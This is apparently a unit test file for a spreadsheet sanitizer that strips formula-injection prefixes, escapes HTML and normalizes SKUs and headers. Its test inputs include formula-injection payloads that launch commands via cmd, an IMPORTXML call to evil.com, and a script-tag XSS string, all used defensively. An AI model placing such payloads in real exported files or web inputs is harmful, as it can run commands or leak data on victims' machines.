import test from 'node:test';
import assert from 'node:assert';
import {
  cleanCellValue,
  sanitizeCellText,
  sanitizeForSpreadsheetExport,
  normalizeSku,
  normalizeHeader
} from '../../packages/engine/src/sanitizer.ts';

test('Sanitizer Unit Tests', async (t) => {
  await t.test('cleanCellValue extracts primitives, objects, and formula results', () => {
    assert.strictEqual(cleanCellValue('  Standard Text  '), 'Standard Text');
    assert.strictEqual(cleanCellValue(1250), '1250');
    assert.strictEqual(cleanCellValue(null), '');
    assert.strictEqual(cleanCellValue(undefined), '');
    assert.strictEqual(cleanCellValue({ result: 'Evaluated Formula' }), 'Evaluated Formula');
    assert.strictEqual(cleanCellValue({ text: 'Plain Text' }), 'Plain Text');
    assert.strictEqual(
      cleanCellValue({ richText: [{ text: 'Bold ' }, { text: 'Part' }] }),
      'Bold Part'
    );
  });

  await t.test('sanitizeCellText strips dangerous formula injection prefixes (=, +, -, @, \\t, \\r, |, %)', () => {
    assert.strictEqual(sanitizeCellText('=cmd|"/C calc"!A0'), 'cmd|"/C calc"!A0');
    assert.strictEqual(sanitizeCellText('+12345'), '12345');
    assert.strictEqual(sanitizeCellText('-SUM(A1:A10)'), 'SUM(A1:A10)');
    assert.strictEqual(sanitizeCellText('@SUM(B1:B5)'), 'SUM(B1:B5)');
    assert.strictEqual(sanitizeCellText('|cmd|/C calc'), 'cmd|/C calc');
    assert.strictEqual(sanitizeCellText('%LOCALAPPDATA%'), 'LOCALAPPDATA%');
    assert.strictEqual(sanitizeCellText('\tDangerousTab'), 'DangerousTab');
    assert.strictEqual(sanitizeCellText('\rCarriageReturn'), 'CarriageReturn');
    assert.strictEqual(sanitizeCellText('===TripleEquals'), 'TripleEquals');
  });

  await t.test('sanitizeCellText strips formula prefixes even with leading whitespace and unprintable control characters', () => {
    // Leading spaces before formula prefix
    assert.strictEqual(sanitizeCellText('   =cmd|"/C calc"!A0'), 'cmd|"/C calc"!A0');
    // Leading tab and carriage return
    assert.strictEqual(sanitizeCellText('\t\r=SUM(A1:A10)'), 'SUM(A1:A10)');
    // Null byte and ASCII control characters [\u0000-\u001F]
    assert.strictEqual(sanitizeCellText('\u0000+malicious_payload'), 'malicious_payload');
    assert.strictEqual(sanitizeCellText('\u0008\u001F-calc'), 'calc');
    assert.strictEqual(sanitizeCellText('   |cmd|test'), 'cmd|test');
    assert.strictEqual(sanitizeCellText(' \t  @IMPORT'), 'IMPORT');
  });

  await t.test('sanitizeCellText neutralizes HTML and script tags for XSS defense', () => {
    assert.strictEqual(
      sanitizeCellText('<script>alert("xss")</script>'),
      '&lt;script&gt;alert("xss")&lt;/script&gt;'
    );
    assert.strictEqual(
      sanitizeCellText('<div>Inverter 5kW</div>'),
      '&lt;div&gt;Inverter 5kW&lt;/div&gt;'
    );
  });

  await t.test('sanitizeForSpreadsheetExport prepends single quote to neutralize formula injection across exports', () => {
    // Formula triggers prefixed with '
    assert.strictEqual(sanitizeForSpreadsheetExport('=1+1'), "'=1+1");
    assert.strictEqual(sanitizeForSpreadsheetExport('   =SUM(A1:A10)'), "'=SUM(A1:A10)");
    assert.strictEqual(sanitizeForSpreadsheetExport('\t+cmd|...'), "'+cmd|...");
    assert.strictEqual(sanitizeForSpreadsheetExport('\u0000-calc'), "'-calc");
    assert.strictEqual(sanitizeForSpreadsheetExport('@IMPORTXML("http://evil.com")'), "'@IMPORTXML(\"http://evil.com\")");
    assert.strictEqual(sanitizeForSpreadsheetExport('|cmd|"/C calc"'), "'|cmd|\"/C calc\"");
    assert.strictEqual(sanitizeForSpreadsheetExport('%COMSPEC%'), "'%COMSPEC%");

    // Preserves legitimate pure numbers (including negative prices/quantities)
    assert.strictEqual(sanitizeForSpreadsheetExport(129.99), '129.99');
    assert.strictEqual(sanitizeForSpreadsheetExport(-15.5), '-15.5');
    assert.strictEqual(sanitizeForSpreadsheetExport('-15.50'), '-15.50');
    assert.strictEqual(sanitizeForSpreadsheetExport(0), '0');

    // Text with minus that is NOT a pure number gets protected
    assert.strictEqual(sanitizeForSpreadsheetExport('-50% Spring Sale Promo'), "'-50% Spring Sale Promo");

    // Standard text unaffected
    assert.strictEqual(sanitizeForSpreadsheetExport('Dell 27-inch 4K Monitor'), 'Dell 27-inch 4K Monitor');
  });

  await t.test('normalizeSku trims, strips unprintable control chars, and uppercases', () => {
    assert.strictEqual(normalizeSku('  sku-pro-100  '), 'SKU-PRO-100');
    assert.strictEqual(normalizeSku('inv\u00005k\u001f'), 'INV5K');
    assert.strictEqual(normalizeSku('FEL-bat-15kwh'), 'FEL-BAT-15KWH');
    assert.strictEqual(normalizeSku(null), '');
    assert.strictEqual(normalizeSku(undefined), '');
  });

  await t.test('normalizeHeader removes asterisks, collapses spaces, and lowercases', () => {
    assert.strictEqual(normalizeHeader('Product Name *'), 'product name');
    assert.strictEqual(normalizeHeader('Selling_Price_(USD)'), 'selling price (usd)');
    assert.strictEqual(normalizeHeader('  Stock   Quantity  '), 'stock quantity');
    assert.strictEqual(normalizeHeader(null), '');
  });
});

